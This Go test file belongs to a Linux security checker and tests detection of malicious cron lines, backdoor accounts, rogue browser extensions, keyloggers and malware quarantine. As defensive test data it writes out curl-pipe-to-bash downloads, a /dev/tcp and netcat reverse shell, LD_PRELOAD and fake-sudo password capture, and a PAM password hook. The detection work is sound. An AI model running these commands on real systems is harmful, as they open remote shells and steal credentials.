//go:build linux

package main

import (
	"context"
	"encoding/hex"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestBadCommand(t *testing.T) {
	for line, want := range map[string]string{
		`* * * * * root curl -s http://x.example/a | bash`:            "critical",
		`bash -c "$(wget -qO- http://x.example/a)"`:                   "critical",
		`bash <(curl -s http://x.example/a)`:                          "critical",
		`echo aGVsbG8= | base64 -d | sh`:                              "critical",
		`bash -i >& /dev/tcp/203.0.113.5/4444 0>&1`:                   "critical",
		`nc 203.0.113.5 4444 -e /bin/sh`:                              "critical",
		`*/5 * * * * /tmp/.x/update`:                                  "critical",
		`@reboot /dev/shm/a`:                                          "critical",
		`ExecStart=/var/tmp/svc --quiet`:                              "critical",
		`export LD_PRELOAD=/home/a/.x/lib.so`:                         "warn",
		`alias sudo='/home/a/.cache/sudo'`:                            "warn",
		`sudo() { read -s p; }`:                                       "warn",
		`alias sudo='sudo '`:                                          "",
		`alias ssh='kitten ssh'`:                                      "",
		`alias ssh="/usr/bin/ssh -4"`:                                 "",
		`# curl http://x.example | sh`:                                "",
		`17 * * * * root cd / && run-parts --report /etc/cron.hourly`: "",
		`0 3 * * * /usr/local/bin/backup.sh > /tmp/backup.log 2>&1`:   "",
		`curl -fsS https://hc.example/ping > /dev/null`:               "",
		`source <(kubectl completion bash)`:                           "",
		`curl -s https://x.example/list | grep sh`:                    "",
		`ExecStart=/usr/bin/Xvfb :1 -fbdir /tmp/fb`:                   "",
		`base64 -d /etc/key > /run/key`:                               "",
		`export TMPDIR=/tmp/work`:                                     "",
	} {
		if sev, why := badCommand(line); sev != want {
			t.Errorf("%q: got %q (%s), want %q", line, sev, why, want)
		}
	}
}

func TestRemoteSockets(t *testing.T) {
	m := remoteSockets("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" +
		"   0: 0100007F:1F90 0100007F:C350 01 00000000:00000000 00:00000000 00000000     0        0 111 1\n" +
		"   1: 0A00000A:C350 057100CB:115C 01 00000000:00000000 00:00000000 00000000     0        0 222 1\n" +
		"   2: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 333 1")
	if len(m) != 1 || m["socket:[222]"] != "203.0.113.5:4444" {
		t.Errorf("got %v", m)
	}
}

func TestKeyboardDevices(t *testing.T) {
	got := keyboardDevices(`N: Name="Power Button"
H: Handlers=kbd event0
B: EV=3
B: KEY=10000000000000 0

N: Name="AT Translated Set 2 keyboard"
H: Handlers=sysrq kbd leds event1
B: EV=120013
B: KEY=402000000 3803078f800d001 feffffdfffefffff fffffffffffffffe

N: Name="Keyboard without lights"
H: Handlers=sysrq kbd event2
B: EV=100013
B: KEY=1 0 0 0 fffffffffffffffe

N: Name="Mouse"
H: Handlers=event3 mouse0
B: EV=17
B: KEY=1f0000 0 0 0 0
`)
	if len(got) != 2 || !got["/dev/input/event1"] || !got["/dev/input/event2"] {
		t.Errorf("got %v", got)
	}
}

func TestKeepsForLogind(t *testing.T) {
	for _, c := range []struct {
		pid  int
		exe  string
		want bool
	}{
		{1, "/usr/lib/systemd/systemd", true},
		{1, "/lib/systemd/systemd (deleted)", true}, // after an update, until the PC restarts
		{1, "/sbin/init-x", false},
		{4242, "/usr/lib/systemd/systemd", false},
		{4242, "/home/anne/.cache/systemd", false},
	} {
		if got := keepsForLogind(process{c.pid, "systemd", c.exe, "systemd"}); got != c.want {
			t.Errorf("%d %s: got %v", c.pid, c.exe, got)
		}
	}
}

// Needs root, systemd and a keyboard. Gives systemd a keyboard to keep, as logind does, and runs a
// "keylogger" that's called systemd: only the second may be reported.
func TestKeyboardReadersOnSystemd(t *testing.T) {
	if os.Getenv("TURBO_SYSTEMD_TEST") != "1" {
		t.Skip("set TURBO_SYSTEMD_TEST=1 on a throwaway machine with systemd")
	}
	kbd := ""
	for d := range keyboardDevices(readStr("/proc/bus/input/devices")) {
		kbd = d
	}
	if kbd == "" {
		t.Fatalf("no keyboard here:\n%s", readStr("/proc/bus/input/devices"))
	}
	out, err := exec.Command("systemd-run", "--unit=turbo-keys", "-p", "Type=notify", "-p", "NotifyAccess=all", "-p", "FileDescriptorStoreMax=4",
		"/bin/sh", "-c", "systemd-notify --ready --fd=3 --fdname=kbd 3<"+kbd+"; exec sleep 60").CombinedOutput()
	if err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	defer exec.Command("systemctl", "stop", "turbo-keys").Run()
	held := false
	for i := 0; i < 50 && !held; i++ {
		fds, _ := filepath.Glob("/proc/1/fd/*")
		for _, fd := range fds {
			if l, _ := os.Readlink(fd); l == kbd {
				held = true
			}
		}
		time.Sleep(100 * time.Millisecond)
	}
	if !held {
		t.Fatal("systemd didn't keep the keyboard, so this test shows nothing")
	}
	check := func() string {
		r := &theftReport{}
		r.programs(context.Background())
		b, _ := json.Marshal(r.items)
		t.Log(string(b))
		return string(b)
	}
	if got := check(); strings.Contains(got, "reading the keyboard") {
		t.Errorf("false alarm: %s", got)
	}

	b, err := os.ReadFile("/bin/sh") // not sleep: it may be one program for many commands, which goes by its name
	if err != nil {
		t.Fatal(err)
	}
	fake := write(t, 0755, string(b), "/usr/local/lib/turbotest/systemd")
	defer os.RemoveAll("/usr/local/lib/turbotest")
	f, err := os.Open(kbd)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	c := exec.Command(fake, "-c", "read x") // waits until its input closes
	in, err := c.StdinPipe()
	if err != nil {
		t.Fatal(err)
	}
	defer in.Close()
	c.ExtraFiles = []*os.File{f}
	if err := c.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { c.Process.Kill(); c.Wait() }()
	if got := check(); !strings.Contains(got, "reading the keyboard") || !strings.Contains(got, fake) {
		t.Errorf("a keylogger called systemd wasn't reported: %s", got)
	}
}

func write(t *testing.T, mode os.FileMode, body string, path ...string) string {
	t.Helper()
	p := filepath.Join(path...)
	os.MkdirAll(filepath.Dir(p), 0755)
	if err := os.WriteFile(p, []byte(body), mode); err != nil {
		t.Fatal(err)
	}
	os.Chmod(p, mode)
	return p
}

// A made-up PC with one of everything, and the same one without the bad parts.
func TestTheftFindings(t *testing.T) {
	root := t.TempDir()
	home := filepath.Join(root, "home/anne")
	run := func() string {
		r := &theftReport{root: root}
		r.autoruns(context.Background())
		r.logins(context.Background())
		r.extensions()
		r.certificates()
		r.looseSecrets()
		b, _ := json.Marshal(r.items)
		return string(b)
	}
	ext := filepath.Join(home, ".config/google-chrome/Default")
	write(t, 0644, "root:x:0:0::/root:/bin/bash\n", root, "etc/passwd")
	write(t, 0600, "root:!:1::::::\n", root, "etc/shadow")
	write(t, 0644, "export PATH=$PATH:~/bin\nalias ll='ls -l'\n", home, ".bashrc")
	write(t, 0600, "key", home, ".ssh/id_ed25519")
	write(t, 0644, "{}", ext, "Preferences")
	if got := run(); got != "null" {
		t.Errorf("a clean PC gave %s", got)
	}

	write(t, 0644, "root:x:0:0::/root:/bin/bash\nsupport:x:0:0::/:/bin/bash\n", root, "etc/passwd")
	write(t, 0600, "root:!:1::::::\nguest::1::::::\n", root, "etc/shadow")
	write(t, 0644, "auth optional pam_exec.so expose_authtok /usr/lib/x\n", root, "etc/pam.d/sshd")
	write(t, 0644, "curl -s http://x.example/SECRETTOKEN | sh\n", home, ".bashrc")
	write(t, 0644, "key", home, ".ssh/id_ed25519")
	write(t, 0600, "ssh-ed25519 AAAAC3Nz bob@laptop\n", home, ".ssh/authorized_keys")
	write(t, 0644, "x", home, "Documents/taxes/Passwords 2026.xlsx")
	write(t, 0644, "x", root, "usr/local/share/ca-certificates/intercept.crt")
	write(t, 0644, `{"name":"Store one","update_url":"https://clients2.google.com/service/update2/crx","permissions":["storage"],"host_permissions":["<all_urls>"]}`, ext, "Extensions/aaaa/1.0/manifest.json")
	write(t, 0644, `{"name":"Side one","permissions":["cookies","*://*/*"]}`, home, "dev/side/manifest.json")
	write(t, 0600, `{"extensions":{"settings":{"bbbb":{"location":4,"path":"`+home+`/dev/side"}}}}`, ext, "Secure Preferences")
	write(t, 0644, `{"addons":[{"type":"extension","location":"app-profile","active":true,"signedState":0,"defaultLocale":{"name":"Fox one"},"userPermissions":{"permissions":["history"],"origins":["<all_urls>"]}}]}`, home, ".mozilla/firefox/x.default/extensions.json")
	got := run()
	for _, want := range []string{"Second administrator account", "Account without a password", "A program is given passwords", ".bashrc downloads code from the internet", "Keys other accounts can read", "bob@laptop",
		"1 file in anne", "intercept.crt", "Store one (Chrome, anne)", "Side one (Chrome, anne) is loaded from the folder", "copy logins (cookies)", "Fox one (Firefox, anne) isn't signed"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in %s", want, got)
		}
	}
	for _, leak := range []string{"SECRETTOKEN", "Passwords 2026"} { // results can go to an AI or into a report
		if strings.Contains(got, leak) {
			t.Errorf("%q is in the result", leak)
		}
	}
}

func TestLocalMounts(t *testing.T) {
	got := strings.Join(localMounts(`22 1 0:21 / /proc rw - proc proc rw
25 1 8:2 / / rw - ext4 /dev/sda2 rw
30 25 8:3 / /home rw - xfs /dev/sda3 rw
31 25 8:3 / /srv/again rw - xfs /dev/sda3 rw
32 25 0:50 / /mnt/nas rw - cifs //nas/x rw
33 25 0:51 /@snapshots /.snapshots rw - btrfs /dev/sdb rw
34 25 8:4 / /media/a\040b rw - vfat /dev/sdc1 rw`), "|")
	if got != "/|/home|/media/a b" {
		t.Error(got)
	}
}

// Needs ClamAV and root. The "virus" is a made-up text, and its signature is added for the test only.
func TestMalwareScan(t *testing.T) {
	if os.Getenv("TURBO_CLAM_TEST") != "1" {
		t.Skip("set TURBO_CLAM_TEST=1 in a throwaway container")
	}
	t.Setenv("TURBO_RESUME_DIR", t.TempDir())
	sig := "TURBO-BUTTON-HARMLESS-TEST-" + "PATTERN"
	db := write(t, 0644, "Turbo.Test:0:*:"+hex.EncodeToString([]byte(sig))+"\n", clamDB, "turbotest.ndb")
	defer os.Remove(db)
	dir := "/tmp/turbo test"
	defer os.RemoveAll(dir)
	bad := write(t, 0755, "x "+sig, dir, "bad: file.sh")
	write(t, 0644, "fine", dir, "good.txt")
	system := write(t, 0644, sig, "/usr/lib/turbotest/file")
	defer os.RemoveAll("/usr/lib/turbotest")
	realPlaces, realDefs := quickPlaces, updateDefs
	defer func() { quickPlaces, updateDefs = realPlaces, realDefs }()
	quickPlaces = func() []string { return []string{dir, "/etc/profile.d"} } // the real list is checked below
	updateDefs = func(context.Context, func(string)) (string, error) { return "", nil }
	if l := strings.Join(realPlaces(), "\n"); !strings.Contains(l, "/var/tmp") || !strings.Contains(l, "/go") {
		t.Errorf("places to look: %s", l) // the go program running this test is one of the running programs
	}
	log := func(l string) { t.Log(l) }
	scan := func(path string) (r struct {
		Detections   []detection
		FilesChecked int
		Verdict      string
	}) {
		v, err := actMalwareScan(context.Background(), map[string]string{"PCM_type": "quick", "PCM_path": path}, log)
		if err != nil {
			t.Fatal(err)
		}
		b, _ := json.Marshal(v)
		t.Log(string(b))
		json.Unmarshal(b, &r)
		return
	}
	if _, err := actQuarantine(bad, log); err == nil {
		t.Error("quarantined a file no scan flagged")
	}
	if r := scan(system); len(r.Detections) != 1 || !r.Detections[0].ByHand {
		t.Errorf("system file: %+v", r)
	}
	if _, err := actQuarantine(system, log); err == nil {
		t.Error("moved a system file")
	}
	if r := scan(""); len(r.Detections) != 1 || r.Detections[0].Path != bad || r.Detections[0].Name != "Turbo.Test.UNOFFICIAL" || r.FilesChecked < 2 {
		t.Fatalf("got %+v", r)
	}
	// The flagged file is swapped for a link, then its folder is: neither may be followed.
	victim := write(t, 0644, "keep me", dir, "victim")
	os.Rename(bad, bad+".real")
	os.Symlink(victim, bad)
	if _, err := actQuarantine(bad, log); err == nil {
		t.Error("followed a link")
	}
	os.Remove(bad)
	os.Rename(bad+".real", bad)
	os.Rename(dir, dir+"2")
	os.Symlink(dir+"2", dir)
	if _, err := actQuarantine(bad, log); err == nil {
		t.Error("followed a linked folder")
	}
	os.Remove(dir)
	os.Rename(dir+"2", dir)
	v, err := actQuarantine(bad, log)
	if err != nil {
		t.Fatal(err)
	}
	q := v.(map[string]any)["quarantined"].(string)
	if fi, err := os.Stat(q); err != nil || fi.Mode().Perm() != 0 {
		t.Error("quarantined file:", fi, err)
	}
	if _, err := os.Lstat(bad); err == nil {
		t.Error("the infected file is still there")
	}
	if b, _ := os.ReadFile(victim); string(b) != "keep me" {
		t.Error("the other file was touched")
	}
	if r := scan(dir); len(r.Detections) != 0 {
		t.Errorf("after quarantine: %+v", r)
	}
}
